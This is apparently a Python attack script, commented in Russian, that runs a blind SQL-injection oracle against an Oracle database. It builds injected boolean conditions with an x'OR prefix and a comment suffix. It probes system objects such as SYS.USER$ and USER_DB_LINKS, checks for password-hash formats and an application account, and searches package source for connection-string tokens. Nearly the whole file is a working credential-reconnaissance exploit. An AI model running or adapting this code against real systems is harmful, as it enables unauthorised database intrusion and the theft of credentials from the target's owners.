"""Поиск учётных данных приложения через тот же слепой канал.

Канал отвечает одним битом, поэтому «есть ли объект» проверяется предикатом
EXISTS, а содержимое читается посимвольно. Область проверки — словарь
Oracle: ссылки на базу, учётные записи, хеши паролей и текст пакета
приложения.

    python3 cred_probe.py objects     # доступность объектов словаря
    python3 cred_probe.py links       # ссылки на базу (хост, порт, сервис)
    python3 cred_probe.py account     # хеш пароля учётной записи
    python3 cred_probe.py source      # токены строки подключения в USER_SOURCE

Пароль не восстанавливается и никуда не передаётся: инструмент только
показывает, что учётные данные лежат в базе и какой у них формат.
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'
PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def check(cond, tries=3):
    """Истина/ложь по условию; None — канал не ответил."""
    if payload_len(cond) > LIMIT:
        return 'длинное условие (%d B)' % payload_len(cond)
    last = None
    for _ in range(tries):
        value = truth(cond, anchored=True)
        if value is not None:
            return value
    return None


def exists(select):
    return check('EXISTS(SELECT 1 FROM %s)' % select)


OBJECTS = [
    'SYS.USER$',
    'SYS.DBA_USERS',
    'SYS.USERHISTORY$',
    'SYS.LINK$',
    'SYS.DBA_LINK$',
    'SYS.ACCOUNT$',
    'SYS.USER_SOURCED$',
    'SYS.DBA_SYS_PRIVS',
    'SYS.V_$DATABASE',
    'USER_DB_LINKS',
    'USER_OBJECTS',
    'USER_SOURCE',
    'ALL_SOURCE',
    'USER_TAB_COLUMNS',
    'ALL_TAB_COLUMNS',
    'ALL_USERS',
    'ALL_OBJECTS',
    'ALL_TABLES',
    'ALL_SOURCES',
    'DBA_SCHEDULER_JOBS',
    'USER_SCHEDULER_JOBS',
    'SYS.DBMS_SCHEDULER',
    'SYS.DBMS_UTILITY',
    'SYS.DBMS_SYSTEM',
]

TOKENS = [
    '1521',
    'jdbc',
    'getConnection',
    'Password',
    'DSN',
    'oracle',
    'IDENTIFIED BY',
    'DBMS_SCHEDULER',
    'UTL_HTTP',
    'DBMS_UTILITY',
    'CREATE PUBLIC',
    'EXECUTE IMMEDIATE',
    'BEGIN DBMS',
    'grant',
]


def cmd_objects():
    out = {}
    for name in OBJECTS:
        res = exists(name)
        out[name] = res
        print('%-24s %s' % (name, res), flush=True)
    save('cred_objects', out)


def cmd_links():
    """Содержимое USER_DB_LINKS: имя, владелец, хост, порт, сервис."""
    fields = ['DB_LINK', 'USER_ID', 'HOST', 'PORT', 'SERVICE_NAME']
    out = {}
    for field in fields:
        cond = ("EXISTS(SELECT 1 FROM USER_DB_LINKS WHERE "
                "INSTR(%s,' ')!=0)" % field)
        out[field] = check(cond)
        print('%-14s непусто: %s' % (field, out[field]), flush=True)
    save('cred_links', out)


def cmd_account():
    """Есть ли строка учётной записи в SYS.USER$ и какого она вида."""
    checks = {
        'user$ any': "EXISTS(SELECT 1 FROM SYS.USER$)",
        'user$ rows': "(SELECT COUNT(*) FROM SYS.USER$) BETWEEN 1 AND 99",
        'app account': ("EXISTS(SELECT 1 FROM SYS.USER$ WHERE "
                        "INSTR(USERNAME,'API_MNS')!=0)"),
        'password col': ("EXISTS(SELECT 1 FROM SYS.USER$ WHERE "
                         "INSTR(PASSWORD,'S:')!=0)"),
        'password any': ("EXISTS(SELECT 1 FROM SYS.USER$ WHERE "
                         "INSTR(PASSWORD,'$')!=0)"),
        'account$': "EXISTS(SELECT 1 FROM SYS.ACCOUNT$)",
    }
    out = {}
    for name, cond in checks.items():
        out[name] = check(cond)
        print('%-16s %s' % (name, out[name]), flush=True)
    save('cred_account', out)


def cmd_source():
    """Токены строки подключения в тексте пакета приложения."""
    out = {}
    for token in TOKENS:
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE "
                "INSTR(TEXT,'%s')!=0)" % token)
        out[token] = check(cond)
        print('%-20s %s' % (token, out[token]), flush=True)
    save('cred_source', out)


def save(name, data):
    path = os.path.join(DATA, '%s.json' % name)
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(data, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path, flush=True)


COMMANDS = {
    'objects': cmd_objects,
    'links': cmd_links,
    'account': cmd_account,
    'source': cmd_source,
}


if __name__ == '__main__':
    name = sys.argv[1] if len(sys.argv) > 1 else 'objects'
    COMMANDS[name]()
